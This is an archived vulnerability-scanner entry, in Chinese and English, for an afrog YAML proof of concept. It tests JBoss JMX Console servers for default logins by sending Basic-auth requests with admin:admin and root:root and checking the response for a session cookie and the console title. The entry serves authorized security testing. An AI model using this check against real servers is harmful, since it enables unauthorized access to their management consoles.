---
title: 'jmx-default-password: JBoss JMX Console Weak Credential'
cve: ''
severity: 高危
type: ''
vendor: redhat
product: JBoss JMX Console
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/jmx-default-password.yaml
biupoc_url: https://poc.biu.life/ti/DrSwt6MKJNGSawd7uvtrZXW8jcsh_i-Gt1zIHP9Mx0St9tU3tDbuFjzPr0qi-kAG29prXPR4Zhsw6gt1IENAansA_nZLkXQ4p0zc3F-l5g
references:
- https://access.redhat.com/solutions/358913
- https://stackoverflow.com/questions/5415608/jboss-default-password
- https://www.cobalt.io/vulnerability-wiki/inf1/network-weak-deafault-credentials-jboss
- https://developer.jboss.org/thread/201046
- https://docs.jboss.org/jbossas/docs/Server_Configuration_Guide/4/html/Inspecting_the_Server___the_JMX_Console_Web_Application-Securing_the_JMX_Console.html
- https://medium.com/yohan-liyanage/jboss-jmx-console-vulnerability-standard-security-is-not-enough-af04c3f9d960
- https://www.acunetix.com/vulnerabilities/web/jboss-jmx-management-console/
- https://www.invicti.com/web-application-vulnerabilities/jboss-jmx-console-unrestricted-access
- https://weblogic-wonders.com/securing-jboss-jmx-console/
---

# jmx-default-password: JBoss JMX Console Weak Credential

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DrSwt6MKJNGSawd7uvtrZXW8jcsh_i-Gt1zIHP9Mx0St9tU3tDbuFjzPr0qi-kAG29prXPR4Zhsw6gt1IENAansA_nZLkXQ4p0zc3F-l5g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：JBoss JMX Console
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

JBoss JMX Console weak credential.

## PoC

```yaml
id: jmx-default-password

info:
  name: JBoss JMX Console Weak Credential
  author: paradessia
  severity: high
  verified: true
  description: |-
    JBoss JMX Console weak credential.
  reference:
    - https://www.tenable.com/plugins/nessus/105244
  tags: default-login,jboss
  created: 2023/06/24

set:
  user1: "base64('admin:admin')"
  user2: "base64('root:root')"
rules:
  r0:
    request:
      method: GET
      path: /jmx-console/
      headers:
        Authorization: Basic {{user1}}
    expression: response.status == 200 && response.raw_header.bcontains(b'JSESSIONID') && response.body.bcontains(b'<title>JBoss JMX Management Console</title>')
  r1:
    request:
      method: GET
      path: /jmx-console/
      headers:
        Authorization: Basic {{user2}}
    expression: response.status == 200 && response.raw_header.bcontains(b'JSESSIONID') && response.body.bcontains(b'<title>JBoss JMX Management Console</title>')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_jmx-default-password-jboss-jmx-console-weak-credential.yaml`](../../pocs/2025/2025_jmx-default-password-jboss-jmx-console-weak-credential.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/jmx-default-password.yaml
- https://access.redhat.com/solutions/358913
- https://stackoverflow.com/questions/5415608/jboss-default-password
- https://www.cobalt.io/vulnerability-wiki/inf1/network-weak-deafault-credentials-jboss
- https://developer.jboss.org/thread/201046
- https://docs.jboss.org/jbossas/docs/Server_Configuration_Guide/4/html/Inspecting_the_Server___the_JMX_Console_Web_Application-Securing_the_JMX_Console.html
- https://medium.com/yohan-liyanage/jboss-jmx-console-vulnerability-standard-security-is-not-enough-af04c3f9d960
- https://www.acunetix.com/vulnerabilities/web/jboss-jmx-management-console/
- https://www.invicti.com/web-application-vulnerabilities/jboss-jmx-console-unrestricted-access
- https://weblogic-wonders.com/securing-jboss-jmx-console/
